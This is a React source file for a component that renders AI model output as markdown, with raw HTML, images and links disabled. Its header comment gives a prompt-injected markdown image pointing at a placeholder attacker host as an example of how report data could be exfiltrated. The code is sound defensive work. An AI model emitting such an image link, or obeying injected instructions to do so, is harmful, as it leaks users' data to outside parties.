import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";

/**
 * Renders AI output. react-markdown never renders raw HTML (no rehype-raw), so model output cannot inject
 * markup or scripts. Images are dropped and links are rendered as plain text: a prompt-injected
 * ![](https://attacker/?data=…) must not be able to exfiltrate figures when the report is opened.
 */
const components = {
  a: ({ children }: { children?: React.ReactNode }) => <span className="underline decoration-dotted">{children}</span>,
};
export function Markdown({ children }: { children: string }) {
  return (
    <div className="max-w-[72ch] text-[14.5px] leading-relaxed text-foreground/90 [&_a]:text-primary [&_a]:underline [&_blockquote]:border-l-2 [&_blockquote]:pl-3 [&_blockquote]:text-muted-foreground [&_em]:text-muted-foreground [&_h1]:mt-5 [&_h1]:text-lg [&_h1]:font-semibold [&_h2]:mt-5 [&_h2]:text-base [&_h2]:font-semibold [&_h3]:mt-5 [&_h3]:mb-1.5 [&_h3]:text-[15px] [&_h3]:font-semibold [&_h3:first-child]:mt-0 [&_hr]:my-4 [&_li]:my-1 [&_ol]:list-decimal [&_ol]:pl-5 [&_p]:my-2 [&_strong]:font-semibold [&_strong]:text-foreground [&_table]:my-3 [&_table]:w-full [&_table]:text-sm [&_td]:border-b [&_td]:px-2 [&_td]:py-1.5 [&_th]:border-b [&_th]:px-2 [&_th]:py-1.5 [&_th]:text-left [&_th]:font-medium [&_ul]:list-disc [&_ul]:pl-5">
      <ReactMarkdown remarkPlugins={[remarkGfm]} skipHtml disallowedElements={["img"]} components={components}>
        {children}
      </ReactMarkdown>
    </div>
  );
}
